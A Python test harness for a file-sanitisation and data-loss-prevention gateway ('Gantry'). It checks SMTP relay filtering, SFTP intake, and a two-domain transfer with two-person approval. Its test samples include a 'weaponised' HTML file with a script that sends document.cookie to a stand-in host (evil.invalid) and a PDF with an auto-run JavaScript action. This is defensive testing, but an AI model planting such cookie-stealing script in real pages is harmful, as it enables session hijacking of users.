#!/usr/bin/env python3
"""
Gantry Live Integration & Two-Domain Proof Harness.

Proves three real-world deployment patterns against live Gantry instances:
  1. Email / Microsoft Exchange SMTP Relay (real RFC 5321/5322 SMTP relay + attachments)
  2. Real SFTP File Intake (real OpenSSH `sftp` upload -> Gantry Watched Folder Connector -> clean output)
  3. Two Separate Information Domains (Domain A: OFFICIAL -> One-Way Diode Bridge -> Domain B: PROTECTED
     with independent Pass-2 verification and live Two-Person Separation-of-Duties enforcement)

Designed to run against two real Gantry containers (e.g. `gantry:latest` on Linux with seccomp-bpf).
"""

from __future__ import annotations

import argparse
import base64
import email
import email.message
import email.policy
import hashlib
import http.cookiejar
import json
import os
import shutil
import smtplib
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any


# ---------------------------------------------------------------------------
# Helpers: Sample Generators (Clean, Weaponised, and Australian PII Leak)
# ---------------------------------------------------------------------------

def build_pdf(text: str, *, with_js: bool = False) -> bytes:
    """Build a valid minimal PDF 1.4 document, optionally containing /OpenAction /JavaScript."""
    stream = f"BT /F1 12 Tf 72 720 Td ({text}) Tj ET".encode("ascii")
    objs: list[bytes] = []
    if with_js:
        objs.append(
            b"<< /Type /Catalog /Pages 2 0 R "
            b"/OpenAction << /Type /Action /S /JavaScript /JS (app.alert('EXPLOIT')) >> >>"
        )
    else:
        objs.append(b"<< /Type /Catalog /Pages 2 0 R >>")
    objs.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objs.append(
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
        b"/Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>"
    )
    objs.append(
        f"<< /Length {len(stream)} >>\nstream\n".encode("ascii")
        + stream
        + b"\nendstream"
    )
    objs.append(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")

    out = bytearray(b"%PDF-1.4\n")
    offsets: list[int] = [0]
    for idx, body in enumerate(objs, start=1):
        offsets.append(len(out))
        out.extend(f"{idx} 0 obj\n".encode("ascii"))
        out.extend(body)
        out.extend(b"\nendobj\n")
    xref_pos = len(out)
    out.extend(f"xref\n0 {len(objs) + 1}\n".encode("ascii"))
    out.extend(b"0000000000 65535 f \n")
    for off in offsets[1:]:
        out.extend(f"{off:010d} 00000 n \n".encode("ascii"))
    out.extend(
        f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\n"
        f"startxref\n{xref_pos}\n%%EOF\n".encode("ascii")
    )
    return bytes(out)


def build_weaponised_html() -> bytes:
    return (
        b"<!DOCTYPE html><html><head><title>Supplier Remittance</title>"
        b"<script>fetch('https://evil.invalid/steal?c='+document.cookie)</script>"
        b"</head><body><h1>Quarterly Remittance Advice</h1>"
        b"<p onclick=\"alert('xss')\">Amount: $12,450.00 AUD</p></body></html>"
    )


def build_clean_csv() -> bytes:
    return (
        b"invoice_id,supplier,amount_aud,status\n"
        b"INV-2026-101,Canberra Paper Co,1420.00,Approved\n"
        b"INV-2026-102,Murrumbidgee Logistics,3890.50,Approved\n"
    )


def build_au_pii_csv() -> bytes:
    # Valid mod-11 Australian TFN test pattern + synthetic AWS key for DLP trigger
    return (
        b"staff_name,tfn,medicare,notes\n"
        b"Alex Citizen,123 456 782,2123 45670 1,AKIAIOSFODNN7EXAMPLE\n"
    )


def sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


# ---------------------------------------------------------------------------
# Gantry HTTP Client
# ---------------------------------------------------------------------------

class GantryClient:
    def __init__(self, base_url: str) -> None:
        self.base_url = base_url.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def request_json(
        self,
        method: str,
        path: str,
        payload: Any = None,
        *,
        raw_bytes: bytes | None = None,
        content_type: str | None = None,
        extra_headers: dict[str, str] | None = None,
    ) -> tuple[int, Any]:
        url = f"{self.base_url}{path}"
        headers: dict[str, str] = {}
        data: bytes | None = None
        if raw_bytes is not None:
            data = raw_bytes
            headers["Content-Type"] = content_type or "application/octet-stream"
        elif payload is not None:
            data = json.dumps(payload).encode("utf-8")
            headers["Content-Type"] = "application/json"
        if extra_headers:
            headers.update(extra_headers)
        req = urllib.request.Request(url, data=data, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=30) as resp:
                body = resp.read()
                try:
                    return resp.status, json.loads(body.decode("utf-8"))
                except Exception:
                    return resp.status, body
        except urllib.error.HTTPError as e:
            body = e.read()
            try:
                return e.code, json.loads(body.decode("utf-8"))
            except Exception:
                return e.code, body.decode("utf-8", errors="replace")

    def request_bytes(self, method: str, path: str) -> tuple[int, bytes]:
        url = f"{self.base_url}{path}"
        req = urllib.request.Request(url, method=method)
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()

    def login(self, username: str, password: str) -> None:
        code, body = self.request_json(
            "POST", "/api/v4/auth/login/", {"user": username, "password": password}
        )
        if code != 200:
            raise RuntimeError(f"Login failed for {username} at {self.base_url}: HTTP {code} {body}")

    def wait_ready(self, timeout: float = 30.0) -> None:
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                code, _ = self.request_json("GET", "/healthz")
                if code == 200:
                    return
            except Exception:
                pass
            time.sleep(0.4)
        raise RuntimeError(f"Gantry at {self.base_url} did not become ready in {timeout}s")

    def cdr_protect(self, filename: str, data: bytes, policy: str = "default") -> tuple[int, bytes, dict[str, Any]]:
        qs = urllib.parse.urlencode({"policy": policy, "name": filename, "include_file": "true"})
        code, body = self.request_json(
            "POST",
            f"/api/v4/cdr/protect/?{qs}",
            raw_bytes=data,
            content_type="application/octet-stream",
        )
        api_resp = body.get("api_response", {}) if isinstance(body, dict) else {}
        san_b64 = api_resp.get("sanitized_base64")
        san_bytes = base64.b64decode(san_b64) if san_b64 else b""
        return code, san_bytes, api_resp

    def gatekeeper_evaluate(self, filename: str, data: bytes, profile: str = "email-gateway") -> tuple[int, Any]:
        return self.request_json(
            "POST",
            "/api/v4/gatekeeper/evaluate",
            {
                "profile": profile,
                "filename": filename,
                "content_base64": base64.b64encode(data).decode("ascii"),
            },
        )


# ---------------------------------------------------------------------------
# Proof 1: Real SMTP Relay Bridge (Simulating Exchange / Postfix Transport)
# ---------------------------------------------------------------------------

class ExchangeGantryRelay:
    """
    Minimal RFC 5321 SMTP relay simulating an Exchange On-Premises / Exchange Online
    smart-host connector or Postfix content filter.

    For every incoming RFC 5322 email:
      - Evaluates the body + each attachment against Gantry's `email-gateway` Gatekeeper profile.
      - Blocks/quarantines emails whose attachment or body violates DLP/policy (returns SMTP 550).
      - Rebuilds allowed attachments cleanly via Gantry Deep CDR (`POST /api/v4/cdr/protect`)
        and delivers the clean reconstructed email to the target Exchange mailbox folder.
    """

    def __init__(self, client: GantryClient, mailbox_dir: Path, quarantine_dir: Path) -> None:
        self.client = client
        self.mailbox_dir = mailbox_dir
        self.quarantine_dir = quarantine_dir
        self.mailbox_dir.mkdir(parents=True, exist_ok=True)
        self.quarantine_dir.mkdir(parents=True, exist_ok=True)
        self.delivered: list[dict[str, Any]] = []
        self.blocked: list[dict[str, Any]] = []
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(("127.0.0.1", 0))
        self.port = self._sock.getsockname()[1]
        self._sock.listen(5)
        self._stop = False
        self._thread = threading.Thread(target=self._serve, daemon=True)

    def start(self) -> None:
        self._thread.start()

    def stop(self) -> None:
        self._stop = True
        try:
            self._sock.close()
        except Exception:
            pass

    def _serve(self) -> None:
        while not self._stop:
            try:
                conn, _ = self._sock.accept()
            except OSError:
                break
            self._handle_conn(conn)

    def _handle_conn(self, conn: socket.socket) -> None:
        with conn:
            f = conn.makefile("rwb")
            f.write(b"220 exchange-relay.agency.gov.au ESMTP Gantry-Bridge\r\n")
            f.flush()
            mail_from = ""
            rcpt_to: list[str] = []
            while True:
                line = f.readline()
                if not line:
                    break
                cmd = line.decode("utf-8", errors="replace").strip()
                upper = cmd.upper()
                if upper.startswith("EHLO") or upper.startswith("HELO"):
                    f.write(b"250-exchange-relay.agency.gov.au\r\n250 OK\r\n")
                elif upper.startswith("MAIL FROM:"):
                    mail_from = cmd[10:].strip()
                    f.write(b"250 OK\r\n")
                elif upper.startswith("RCPT TO:"):
                    rcpt_to.append(cmd[8:].strip())
                    f.write(b"250 OK\r\n")
                elif upper == "DATA":
                    f.write(b"354 End data with <CR><LF>.<CR><LF>\r\n")
                    f.flush()
                    raw_lines: list[bytes] = []
                    while True:
                        dline = f.readline()
                        if not dline or dline in (b".\r\n", b".\n"):
                            break
                        if dline.startswith(b".."):
                            dline = dline[1:]
                        raw_lines.append(dline)
                    raw_email = b"".join(raw_lines)
                    ok, msg_reply = self._process_email(mail_from, rcpt_to, raw_email)
                    code = b"250" if ok else b"550"
                    f.write(code + b" " + msg_reply.encode("ascii", errors="replace") + b"\r\n")
                elif upper == "QUIT":
                    f.write(b"221 Bye\r\n")
                    f.flush()
                    break
                else:
                    f.write(b"250 OK\r\n")
                f.flush()

    def _process_email(self, mail_from: str, rcpt_to: list[str], raw_email: bytes) -> tuple[bool, str]:
        parsed = email.message_from_bytes(raw_email, policy=email.policy.default)
        subject = str(parsed.get("Subject", "(no subject)"))

        # 1. Inspect the full RFC 5322 `.eml` message itself via Gantry (`email-gateway` profile)
        #    for header/body DLP leaks (e.g. Australian TFN, Medicare, AWS keys) and email threats.
        eml_cdr_code, eml_clean_bytes, _ = self.client.cdr_protect("inbound.eml", raw_email, policy="default")
        if eml_cdr_code != 200 or not eml_clean_bytes:
            q_path = self.quarantine_dir / f"blocked-{len(self.blocked) + 1}.eml"
            q_path.write_bytes(raw_email)
            self.blocked.append({"subject": subject, "from": mail_from, "part": "inbound.eml", "action": "cdr_blocked"})
            return False, f"5.7.1 Blocked by Gantry EML CDR (HTTP {eml_cdr_code})"

        # 2. For every attachment: run Deep CDR rebuild first (stripping /JavaScript, <script>, macros),
        #    then enforce Gatekeeper (`email-gateway`) DLP + threat policy on the result.
        clean_attachments: list[tuple[str, bytes, str, str]] = []
        for part in parsed.walk():
            if part.is_multipart():
                continue
            fname = part.get_filename()
            if not fname:
                # Plain-text body: scan with Proactive DLP (`POST /api/v4/dlp/scan`)
                body_bytes = part.get_payload(decode=True) or b""
                if body_bytes:
                    dlp_code, dlp_resp = self.client.request_json(
                        "POST",
                        "/api/v4/dlp/scan",
                        {
                            "policy": "default",
                            "filename": "email-body.txt",
                            "content_base64": base64.b64encode(body_bytes).decode("ascii"),
                        },
                    )
                    dlp_api = dlp_resp.get("api_response", {}) if isinstance(dlp_resp, dict) else {}
                    if dlp_code == 200 and int(dlp_api.get("total_matches", 0)) > 0:
                        self.blocked.append({"subject": subject, "from": mail_from, "part": "email-body.txt", "action": "dlp_block"})
                        return False, "5.7.1 Blocked by Gantry DLP (sensitive data in email body)"
                continue

            payload = part.get_payload(decode=True) or b""
            if not payload:
                continue

            orig_sha = sha256_hex(payload)
            cdr_code, clean_bytes, _ = self.client.cdr_protect(fname, payload, policy="default")
            if cdr_code != 200 or not clean_bytes:
                q_path = self.quarantine_dir / f"blocked-{len(self.blocked) + 1}.eml"
                q_path.write_bytes(raw_email)
                self.blocked.append({"subject": subject, "from": mail_from, "part": fname, "action": "cdr_blocked"})
                return False, f"5.7.1 Blocked by Gantry CDR fail-closed ({fname}, HTTP {cdr_code})"

            gk_code, gk_resp = self.client.gatekeeper_evaluate(fname, clean_bytes, profile="email-gateway")
            api_resp = gk_resp.get("api_response", {}) if isinstance(gk_resp, dict) else {}
            decision = api_resp.get("decision", {}) if isinstance(api_resp, dict) else {}
            action = str(decision.get("final_action", "block")).lower()
            allowed = bool(decision.get("allowed", False))
            reasons = decision.get("blocked_reasons", [])

            if gk_code != 200 or (not allowed) or action in ("block", "quarantine", "reject"):
                q_path = self.quarantine_dir / f"blocked-{len(self.blocked) + 1}.eml"
                q_path.write_bytes(raw_email)
                self.blocked.append({
                    "subject": subject,
                    "from": mail_from,
                    "part": fname,
                    "action": action,
                    "reasons": reasons,
                })
                return False, f"5.7.1 Blocked by Gantry email-gateway ({action}: {fname})"

            clean_sha = sha256_hex(clean_bytes)
            part.set_payload(base64.b64encode(clean_bytes).decode("ascii"))
            if "Content-Transfer-Encoding" in part:
                part.replace_header("Content-Transfer-Encoding", "base64")
            else:
                part.add_header("Content-Transfer-Encoding", "base64")
            clean_attachments.append((fname, clean_bytes, orig_sha, clean_sha))

        out_path = self.mailbox_dir / f"delivered-{len(self.delivered) + 1}.eml"
        out_path.write_bytes(parsed.as_bytes())
        self.delivered.append({
            "subject": subject,
            "from": mail_from,
            "to": rcpt_to,
            "path": str(out_path),
            "attachments": [
                {"filename": f, "orig_sha": o[:12], "clean_sha": c[:12], "changed": o != c, "bytes": b}
                for (f, b, o, c) in clean_attachments
            ],
        })
        return True, "2.0.0 Delivered clean via Gantry"


def send_smtp_email(port: int, subject: str, body: str, attachments: list[tuple[str, str, bytes]]) -> tuple[bool, str]:
    msg = email.message.EmailMessage()
    msg["From"] = "supplier@external-partner.example"
    msg["To"] = "grants@agency.gov.au"
    msg["Subject"] = subject
    msg.set_content(body)
    for fname, mime, data in attachments:
        maintype, subtype = mime.split("/", 1)
        msg.add_attachment(data, maintype=maintype, subtype=subtype, filename=fname)
    try:
        with smtplib.SMTP("127.0.0.1", port, timeout=30) as smtp:
            smtp.send_message(msg)
        return True, "250 Delivered"
    except smtplib.SMTPResponseException as e:
        return False, f"{e.smtp_code} {e.smtp_error.decode('utf-8', errors='replace')}"


# ---------------------------------------------------------------------------
# Main End-to-End Proof Runner
# ---------------------------------------------------------------------------

def run_proof(args: argparse.Namespace) -> int:
    results: list[dict[str, Any]] = []

    def record(suite: str, name: str, passed: bool, detail: str) -> None:
        status = "PASS" if passed else "FAIL"
        print(f"[{status}] {suite} :: {name} -- {detail}")
        results.append({"suite": suite, "name": name, "passed": passed, "detail": detail})

    dom_a = GantryClient(args.domain_a_url)
    dom_b = GantryClient(args.domain_b_url)
    dom_a.wait_ready()
    dom_b.wait_ready()
    dom_a.login(args.admin_user, args.admin_pass)
    dom_b.login(args.admin_user, args.admin_pass)

    # Confirm both domains run AU PSPF/ISM + seccomp-bpf status
    for label, client in [("Domain-A (OFFICIAL)", dom_a), ("Domain-B (PROTECTED)", dom_b)]:
        code, status_resp = client.request_json("GET", "/api/v4/system/status")
        api_res = status_resp.get("api_response", {}) if isinstance(status_resp, dict) else {}
        mode = str(api_res.get("sandbox_mode", "unknown"))
        record("0-Platform", f"{label} health & sandbox", code == 200 and "seccomp-bpf" in mode, f"sandbox={mode}")

    # =========================================================================
    # PROOF 1: EMAIL / EXCHANGE SMTP RELAY BRIDGE
    # =========================================================================
    with tempfile.TemporaryDirectory(prefix="gantry-exchange-proof-") as tmp_mail:
        mail_root = Path(tmp_mail)
        relay = ExchangeGantryRelay(dom_a, mail_root / "exchange-inbox", mail_root / "exchange-quarantine")
        relay.start()
        try:
            # 1a. Clean PDF email
            ok, rep = send_smtp_email(
                relay.port,
                "Q4 Board Pack (Clean PDF)",
                "Please find the clean Q4 board pack attached.",
                [("board-pack.pdf", "application/pdf", build_pdf("Q4 Board Pack - Clean"))],
            )
            record("1-Exchange-SMTP", "Clean PDF email delivered", ok and len(relay.delivered) == 1, rep)

            # 1b. Weaponised PDF (/JavaScript) + Weaponised HTML (<script>) email
            evil_pdf = build_pdf("Supplier Invoice 2026", with_js=True)
            evil_html = build_weaponised_html()
            ok, rep = send_smtp_email(
                relay.port,
                "Supplier Invoice (Weaponised Attachments)",
                "Invoice attached.",
                [
                    ("invoice.pdf", "application/pdf", evil_pdf),
                    ("remittance.html", "text/html", evil_html),
                ],
            )
            delivered_evil = relay.delivered[-1] if ok and relay.delivered else {}
            atts = {a["filename"]: a for a in delivered_evil.get("attachments", [])}
            pdf_clean_bytes = atts.get("invoice.pdf", {}).get("bytes", b"")
            html_clean_bytes = atts.get("remittance.html", {}).get("bytes", b"")
            pdf_stripped = (
                b"/JavaScript" not in pdf_clean_bytes
                and b"/OpenAction" not in pdf_clean_bytes
                and pdf_clean_bytes.startswith(b"%PDF-")
            )
            html_stripped = b"<script" not in html_clean_bytes.lower() and b"onclick" not in html_clean_bytes.lower()
            record(
                "1-Exchange-SMTP",
                "Weaponised PDF + HTML rebuilt clean before Exchange delivery",
                ok and pdf_stripped and html_stripped,
                f"pdf_sha {atts.get('invoice.pdf', {}).get('orig_sha')}->{atts.get('invoice.pdf', {}).get('clean_sha')}, "
                f"html_sha {atts.get('remittance.html', {}).get('orig_sha')}->{atts.get('remittance.html', {}).get('clean_sha')}",
            )

            # 1c. Email containing Australian TFN + AWS key leak -> blocked before delivery
            ok, rep = send_smtp_email(
                relay.port,
                "Staff Payroll Export (AU TFN Leak)",
                "Payroll CSV attached.",
                [("payroll.csv", "text/csv", build_au_pii_csv())],
            )
            record(
                "1-Exchange-SMTP",
                "Australian TFN/secret leak email blocked before Exchange delivery",
                (not ok) and ("550" in rep) and len(relay.blocked) == 1,
                rep,
            )
        finally:
            relay.stop()

    # =========================================================================
    # PROOF 2: REAL SFTP TOOL UPLOAD -> GANTRY WATCHED FOLDER CONNECTOR
    # =========================================================================
    dom_a_transfers = Path(args.domain_a_data_dir) / "transfers"
    for sub in ("sftp-in", "sftp-clean", "sftp-quarantine"):
        (dom_a_transfers / sub).mkdir(parents=True, exist_ok=True)

    # Configure Domain A Watched Folder Connector (`sftp-intake`)
    conn_a_payload = {
        "id": "sftp-intake",
        "name": "External Partner SFTP Intake",
        "kind": "watched_folder",
        "enabled": True,
        "watch_subdir": "sftp-in",
        "output_subdir": "sftp-clean",
        "quarantine_subdir": "sftp-quarantine",
        "profile_name": "default",
        "directional_policy_name": "one-way-low-to-high",
        "classification": "OFFICIAL",
        "target_classification": "OFFICIAL",
        "poll_interval_secs": 30,
        "delete_source_after_ingest": True,
    }
    code, body = dom_a.request_json("PUT", "/api/v4/transfer/connectors/sftp-intake", conn_a_payload)
    record("2-SFTP-Tool", "Configure Domain-A SFTP watched-folder connector", code == 200, f"HTTP {code}")

    # Upload 4 real files via actual OpenSSH `/usr/bin/sftp`:
    #   1. clean-briefing.pdf (clean PDF -> auto-released clean to sftp-clean/)
    #   2. invoices.csv (clean CSV -> auto-released clean to sftp-clean/)
    #   3. weaponised-contract.pdf (/OpenAction /JavaScript -> caught & quarantined with rebuilt clean copy)
    #   4. leaked-tfns.csv (Australian TFN + AWS key -> caught & quarantined by DLP)
    with tempfile.TemporaryDirectory(prefix="gantry-sftp-client-") as tmp_sftp:
        client_dir = Path(tmp_sftp)
        (client_dir / "clean-briefing.pdf").write_bytes(build_pdf("Q4 Agency Briefing - Clean"))
        (client_dir / "invoices.csv").write_bytes(build_clean_csv())
        (client_dir / "weaponised-contract.pdf").write_bytes(build_pdf("Partner Contract 2026", with_js=True))
        (client_dir / "leaked-tfns.csv").write_bytes(build_au_pii_csv())

        if args.sftp_host and args.sftp_port and args.sftp_key:
            batch_file = client_dir / "upload.sftp"
            batch_file.write_text(
                f"cd {args.sftp_remote_dir}\n"
                f"put {client_dir / 'clean-briefing.pdf'}\n"
                f"put {client_dir / 'invoices.csv'}\n"
                f"put {client_dir / 'weaponised-contract.pdf'}\n"
                f"put {client_dir / 'leaked-tfns.csv'}\n"
                f"ls -la\n",
                encoding="utf-8",
            )
            proc = subprocess.run(
                [
                    "sftp",
                    "-i", args.sftp_key,
                    "-P", str(args.sftp_port),
                    "-o", "StrictHostKeyChecking=no",
                    "-o", "UserKnownHostsFile=/dev/null",
                    "-b", str(batch_file),
                    f"{args.sftp_user}@{args.sftp_host}",
                ],
                capture_output=True,
                text=True,
                timeout=30,
            )
            uploaded_ok = proc.returncode == 0
            record(
                "2-SFTP-Tool",
                "Real OpenSSH `sftp` client upload (4 files) into Gantry intake folder",
                uploaded_ok,
                f"sftp exit={proc.returncode} ({args.sftp_user}@{args.sftp_host}:{args.sftp_port}/{args.sftp_remote_dir})",
            )
        else:
            for fname in ("clean-briefing.pdf", "invoices.csv", "weaponised-contract.pdf", "leaked-tfns.csv"):
                shutil.copy2(client_dir / fname, dom_a_transfers / "sftp-in" / fname)
            record("2-SFTP-Tool", "Staged SFTP intake files", True, "local watch dir")

    # Trigger Domain A Watched Folder Connector sweep
    code, sweep_a = dom_a.request_json("POST", "/api/v4/transfer/connectors/sftp-intake/run", {})
    sweep_api = sweep_a.get("api_response", {}) if isinstance(sweep_a, dict) else {}
    sftp_in_remaining = list((dom_a_transfers / "sftp-in").iterdir())
    sftp_clean_files = list((dom_a_transfers / "sftp-clean").iterdir())
    sftp_quar_files = list((dom_a_transfers / "sftp-quarantine").iterdir())
    sweep_file_map = {f.get("filename"): f for f in sweep_api.get("results", [])}

    clean_pdf_matches = [p for p in sftp_clean_files if p.name.endswith("clean-briefing.pdf")]
    clean_csv_matches = [p for p in sftp_clean_files if p.name.endswith("invoices.csv")]
    weaponised_status = sweep_file_map.get("weaponised-contract.pdf", {}).get("status")
    tfn_status = sweep_file_map.get("leaked-tfns.csv", {}).get("status")

    record(
        "2-SFTP-Tool",
        "Gantry swept SFTP intake: released clean files, quarantined weaponised PDF & TFN leak, deleted originals",
        (
            code == 200
            and len(sftp_in_remaining) == 0
            and len(clean_pdf_matches) == 1
            and len(clean_csv_matches) == 1
            and weaponised_status == "quarantined"
            and tfn_status == "quarantined"
        ),
        f"processed={sweep_api.get('processed')} clean={len(sftp_clean_files)} quarantined={len(sftp_quar_files)} "
        f"weaponised_pdf={weaponised_status} tfn_csv={tfn_status} remaining_in={len(sftp_in_remaining)}",
    )

    # Also verify Domain-A Deep CDR rebuilt `weaponised-contract.pdf` cleanly when disarmed directly
    cdr_code, rebuilt_contract, _ = dom_a.cdr_protect(
        "weaponised-contract.pdf", build_pdf("Partner Contract 2026", with_js=True), policy="default"
    )
    rebuilt_ok = (
        cdr_code == 200
        and rebuilt_contract.startswith(b"%PDF-")
        and b"/JavaScript" not in rebuilt_contract
        and b"/OpenAction" not in rebuilt_contract
    )
    record(
        "2-SFTP-Tool",
        "Domain-A Deep CDR stripped /OpenAction /JavaScript from weaponised PDF",
        rebuilt_ok,
        f"HTTP {cdr_code} rebuilt_sha={sha256_hex(rebuilt_contract)[:12]} size={len(rebuilt_contract)}B",
    )

    # =========================================================================
    # PROOF 3: TWO SEPARATE INFORMATION DOMAINS (OFFICIAL -> PROTECTED)
    # =========================================================================
    dom_b_transfers = Path(args.domain_b_data_dir) / "transfers"
    for sub in ("diode-in", "high-side-clean", "high-side-quarantine"):
        (dom_b_transfers / sub).mkdir(parents=True, exist_ok=True)

    # 3a. Create an independent reviewer account on Domain B (PROTECTED) for Separation of Duties
    reviewer_pass = "Reviewer!Proof2026#Au"
    code, u_resp = dom_b.request_json(
        "POST",
        "/api/v4/user/reviewer/",
        {
            "uname": "reviewer",
            "name": "High-Side Release Officer",
            "email": "reviewer@protected.agency.gov.au",
            "password": reviewer_pass,
            "is_admin": True,
            "roles": ["admin", "user"],
            "classification": "TOP SECRET",
            "is_active": True,
        },
    )
    record("3-Two-Domain", "Provision independent high-side reviewer on Domain-B (PROTECTED)", code in (200, 201), f"HTTP {code}")

    # 3b. Configure Domain B (PROTECTED) cross-domain diode intake connector
    # Use `external-exchange` directional policy which enforces Mandatory Separation of Duties
    # (holds incoming file in PendingReview so a second person must approve release)
    conn_b_payload = {
        "id": "diode-from-official",
        "name": "One-Way Diode From Domain-A (OFFICIAL)",
        "kind": "watched_folder",
        "enabled": True,
        "watch_subdir": "diode-in",
        "output_subdir": "high-side-clean",
        "quarantine_subdir": "high-side-quarantine",
        "profile_name": "zero-trust",
        "directional_policy_name": "external-exchange",
        "classification": "OFFICIAL",
        "target_classification": "PROTECTED",
        "poll_interval_secs": 30,
        "delete_source_after_ingest": True,
    }
    code, body = dom_b.request_json("PUT", "/api/v4/transfer/connectors/diode-from-official", conn_b_payload)
    record("3-Two-Domain", "Configure Domain-B (PROTECTED) diode connector", code == 200, f"HTTP {code}")

    # 3c. One-Way Cross-Domain Handover: copy Domain A's rebuilt clean PDF (from weaponised-contract.pdf)
    #     into Domain B's diode-in staging folder!
    domain_a_clean_pdf = rebuilt_contract
    domain_a_clean_sha = sha256_hex(domain_a_clean_pdf)
    (dom_b_transfers / "diode-in" / "partner-contract-clean.pdf").write_bytes(domain_a_clean_pdf)

    # 3d. Domain B sweeps diode-in -> runs independent Pass-2 `zero-trust` verification and
    #     auto-releases clean low-to-high (`OFFICIAL` -> `PROTECTED`) file into `high-side-clean/`!
    code, sweep_b = dom_b.request_json("POST", "/api/v4/transfer/connectors/diode-from-official/run", {})
    sweep_b_api = sweep_b.get("api_response", {}) if isinstance(sweep_b, dict) else {}
    b_files = sweep_b_api.get("results", [])
    high_side_clean_files = list((dom_b_transfers / "high-side-clean").iterdir())
    high_side_ok = False
    high_side_sha = ""
    if high_side_clean_files:
        hs_bytes = high_side_clean_files[0].read_bytes()
        high_side_sha = sha256_hex(hs_bytes)
        high_side_ok = hs_bytes.startswith(b"%PDF-") and b"/JavaScript" not in hs_bytes and b"/OpenAction" not in hs_bytes
    record(
        "3-Two-Domain",
        "Domain-B (PROTECTED) independently re-verified Domain-A clean PDF via diode and delivered to high-side",
        code == 200 and len(b_files) == 1 and b_files[0].get("status") == "released" and high_side_ok,
        f"status={b_files[0].get('status') if b_files else 'none'} domain_a_sha={domain_a_clean_sha[:12]} high_side_sha={high_side_sha[:12]}",
    )

    # 3e. Controlled High-to-Low Cross-Domain Release (`PROTECTED` -> `OFFICIAL`) on Domain B
    #     under `external-exchange` policy -> MUST hold in Quarantine for Mandatory Two-Person SoD!
    code, sub_resp = dom_b.request_json(
        "POST",
        "/api/v4/transfer/submit",
        {
            "filename": "ministerial-brief-declassified.pdf",
            "content_base64": base64.b64encode(build_pdf("Declassified Summary 2026")).decode("ascii"),
            "policy": "external-exchange",
            "profile": "zero-trust",
            "classification": "PROTECTED",
            "target_classification": "OFFICIAL",
        },
    )
    sub_api = sub_resp.get("api_response", {}) if isinstance(sub_resp, dict) else {}
    transfer_obj = sub_api.get("transfer", {}) if isinstance(sub_api, dict) else {}
    q_id = transfer_obj.get("id")
    q_status = transfer_obj.get("status")
    record(
        "3-Two-Domain",
        "Controlled high-to-low transfer (PROTECTED -> OFFICIAL) held in Domain-B Quarantine for SoD review",
        code == 200 and bool(q_id) and q_status == "pending_review",
        f"HTTP {code} quarantine_id={q_id} status={q_status}",
    )

    # 3f. Separation of Duties negative test: `admin` (submitter) CANNOT approve their own transfer!
    code, sod_block = dom_b.request_json(
        "POST",
        f"/api/v4/transfer/quarantine/{q_id}/review",
        {"action": "approve", "justification": "Self-approval attempt by submitter"},
    )
    record(
        "3-Two-Domain",
        "Separation of Duties blocked submitter self-approval on Domain-B",
        code == 403,
        f"HTTP {code} ({sod_block.get('api_error_message', '') if isinstance(sod_block, dict) else sod_block})",
    )

    # 3g. Separation of Duties positive test: independent `reviewer` approves release on Domain-B!
    dom_b_reviewer = GantryClient(args.domain_b_url)
    dom_b_reviewer.login("reviewer", reviewer_pass)
    code, approve_resp = dom_b_reviewer.request_json(
        "POST",
        f"/api/v4/transfer/quarantine/{q_id}/review",
        {"action": "approve", "justification": "Verified declassified summary; approving PROTECTED -> OFFICIAL release"},
    )
    app_api = approve_resp.get("api_response", {}) if isinstance(approve_resp, dict) else {}
    app_transfer = app_api.get("transfer", app_api) if isinstance(app_api, dict) else {}
    released_status = app_transfer.get("status")
    record(
        "3-Two-Domain",
        "Independent reviewer approved and released controlled cross-domain transfer on Domain-B",
        code == 200 and released_status in ("released", "approved_released"),
        f"HTTP {code} status={released_status} target={app_transfer.get('target_classification')}",
    )

    # 3h. Download released artifact on Domain-B and prove bit-clean integrity
    dl_code, released_bytes = dom_b_reviewer.request_bytes(
        "GET", f"/api/v4/transfer/quarantine/{q_id}/download"
    )
    dl_ok = (
        dl_code == 200
        and released_bytes.startswith(b"%PDF-")
        and b"/JavaScript" not in released_bytes
        and b"/OpenAction" not in released_bytes
    )
    record(
        "3-Two-Domain",
        "Released cross-domain file downloaded intact and verified clean",
        dl_ok,
        f"HTTP {dl_code} sha={sha256_hex(released_bytes)[:12]} size={len(released_bytes)}B",
    )

    # Summary
    passed = sum(1 for r in results if r["passed"])
    total = len(results)
    print(f"\n=== GANTRY INTEGRATION & TWO-DOMAIN PROOF SUMMARY: {passed}/{total} PASSED ===")
    if args.json_out:
        Path(args.json_out).write_text(json.dumps({"passed": passed, "total": total, "results": results}, indent=2))
    return 0 if passed == total else 1


def main() -> int:
    p = argparse.ArgumentParser(description="Gantry live Exchange, SFTP & Two-Domain proof harness")
    p.add_argument("--domain-a-url", required=True)
    p.add_argument("--domain-b-url", required=True)
    p.add_argument("--domain-a-data-dir", required=True)
    p.add_argument("--domain-b-data-dir", required=True)
    p.add_argument("--admin-user", default="admin")
    p.add_argument("--admin-pass", required=True)
    p.add_argument("--sftp-host", default="")
    p.add_argument("--sftp-port", type=int, default=0)
    p.add_argument("--sftp-user", default="partner")
    p.add_argument("--sftp-key", default="")
    p.add_argument("--sftp-remote-dir", default="sftp-in")
    p.add_argument("--json-out", default="")
    return run_proof(p.parse_args())


if __name__ == "__main__":
    sys.exit(main())
